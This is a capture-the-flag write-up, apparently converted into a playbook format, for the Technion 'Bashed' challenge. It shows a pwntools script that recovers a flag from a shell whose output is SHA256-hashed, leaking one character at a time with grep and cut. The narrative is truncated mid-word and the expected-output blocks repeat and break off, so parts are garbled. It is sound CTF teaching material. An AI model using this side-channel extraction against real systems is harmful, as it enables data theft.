# Bashed

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C1FA33483E0D6A41`
> Repository: Dvd848/CTFs
> Original path: 2020_Technion/Bashed.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2020_Technion/Bashed.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** 2020 Technion
**Difficulty:** 

## Description

My friend created an interactive shell and hid a flag on the machine, he says the shell is so protected that even the outputs are sha256 hashed so only people who know the files can view them, see if you can extract the flag

## Concept

My friend created an interactive shell and hid a flag on the machine, he says the shell is so protected that even the outputs are sha256 hashed so only people who know the files can view them, see if you can extract the flag

## Objective

Reproduce the documented solution for Bashed and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)

## Tools

netcat, python, pwntools, file

## Phases

### exploitation: Solution

Let's connect to the attached service: We receive what looks like a SHA256 hash of the output. Let's verify it by comparing the output to an expected output such as "No such file or directory": This confirms our theory. Let's assume that we have a command which would output the flag to the shell. Our problem is that we'll just get the SHA256 hash of the flag, which is not so useful. But what if we can get the shell to output just one letter from the flag? We can easily precalculate the SHA256 ou

```bash
root@kali:/media/sf_CTFs/technion/Bashed/1# grep -r cstechnion
fake.txt:<REDACTED_FLAG>
root@kali:/media/sf_CTFs/technion/Bashed/1# grep -h -r cstechnion
<REDACTED_FLAG>
root@kali:/media/sf_CTFs/technion/Bashed/1# grep -h -r cstechnion | cut -c 1
c
root@kali:/media/sf_CTFs/technion/Bashed/1# grep -h -r cstechnion | cut -c 2
s
```

**Expected:** root@kali:/media/sf_CTFs/technion/Bashed# nc ctf.cs.technion.ac.il 4014
$ ls -al
b4d84c87064e2171e798dba9bd7694dae32dd70690b545dc267437883161686d
...
root@kali:/media/sf_CTFs/technion/Bashed# cat no_such_file
cat: no_such_file: No such file or directory
root@kali:/media/sf_CTFs/technion/Bashed# cat no_such_file 2>&1 | sha256sum
b14135ee8db7625c72e7c6fad248fab0b6afa055223fb9cb889be28efac6233e  -
root@kali:/media/sf_CTFs/technion/Bashed# nc ctf.cs.technion.ac.il 4014
$ cat no_such_file
b14135ee8db7625c72e7c6fad248fab0b6afa055223fb9cb889be28efac6233e
...
root@kali:/media/sf_CTFs/technion/Bashed# python3 solve.py
[+] Opening connection to ctf.cs.technion.ac.il on port 4014: Done
[*] hash: a3a5e715f0cc574a73c3f9bebb6bc24f32ffd5b67b387244c2c909da779a1478, mapped to 'c'
[*] hash: cbc80bb5c0c0f8944bf73b3a429505ac5cde16644978bc9a1e74c5755f8ca556, mapped to 's'
[*] hash: fe8edeeb98cc6d3b93cf2d57000254b84bd9eba34b4df7ce4b87db8b937b7703, mapped to 't'
[*] hash: a2bbdb2de53523b8099b37013f251546f3d65dbe7a0774fa41af0a4176992fd4, mapped to 'e'
[*] hash: a3a5e715f0cc574a73c3f9bebb6bc24f32ffd5b67b387244c2c909da779a1478, mapped to 'c'
[*] hash: 91ee5e9f42ba3d34e414443b36a27b797a56a47aad6bb1e4c1769e69

### exploitation: Solution (command 2)

Let's connect to the attached service: We receive what looks like a SHA256 hash of the output. Let's verify it by comparing the output to an expected output such as "No such file or directory": This confirms our theory. Let's assume that we have a command which would output the flag to the shell. Our problem is that we'll just get the SHA256 hash of the flag, which is not so useful. But what if we can get the shell to output just one letter from the flag? We can easily precalculate the SHA256 ou

```python
from pwn import *
import hashlib
import string
import itertools

r = remote("ctf.cs.technion.ac.il", 4014)

def get_command_sha256(command):
    r.sendlineafter("$ ", command)
    output = r.recvline()
    return output.decode("ascii").strip()

hash_dict = {}
for c in string.printable:
    digest = hashlib.sha256(f"{c}\n".encode("ascii")).hexdigest()
    hash_dict[digest] = c

flag = ""

for i in itertools.count(start = 1):
    hash = get_command_sha256(f"grep -h -r cstechnion |  cut -c {i}")
    character = hash_dict[hash]
    log.info(f"hash: {hash}, mapped to '{character}'")
    flag += character
    if character == "}":
        break

log.success("Flag: {}".format("".join(flag)))
```

**Expected:** root@kali:/media/sf_CTFs/technion/Bashed# nc ctf.cs.technion.ac.il 4014
$ ls -al
b4d84c87064e2171e798dba9bd7694dae32dd70690b545dc267437883161686d
...
root@kali:/media/sf_CTFs/technion/Bashed# cat no_such_file
cat: no_such_file: No such file or directory
root@kali:/media/sf_CTFs/technion/Bashed# cat no_such_file 2>&1 | sha256sum
b14135ee8db7625c72e7c6fad248fab0b6afa055223fb9cb889be28efac6233e  -
root@kali:/media/sf_CTFs/technion/Bashed# nc ctf.cs.technion.ac.il 4014
$ cat no_such_file
b14135ee8db7625c72e7c6fad248fab0b6afa055223fb9cb889be28efac6233e
...
root@kali:/media/sf_CTFs/technion/Bashed# python3 solve.py
[+] Opening connection to ctf.cs.technion.ac.il on port 4014: Done
[*] hash: a3a5e715f0cc574a73c3f9bebb6bc24f32ffd5b67b387244c2c909da779a1478, mapped to 'c'
[*] hash: cbc80bb5c0c0f8944bf73b3a429505ac5cde16644978bc9a1e74c5755f8ca556, mapped to 's'
[*] hash: fe8edeeb98cc6d3b93cf2d57000254b84bd9eba34b4df7ce4b87db8b937b7703, mapped to 't'
[*] hash: a2bbdb2de53523b8099b37013f251546f3d65dbe7a0774fa41af0a4176992fd4, mapped to 'e'
[*] hash: a3a5e715f0cc574a73c3f9bebb6bc24f32ffd5b67b387244c2c909da779a1478, mapped to 'c'
[*] hash: 91ee5e9f42ba3d34e414443b36a27b797a56a47aad6bb1e4c1769e69

## Source

- Repository: `Dvd848/CTFs`
- Path: `2020_Technion/Bashed.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2020_Technion/Bashed.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
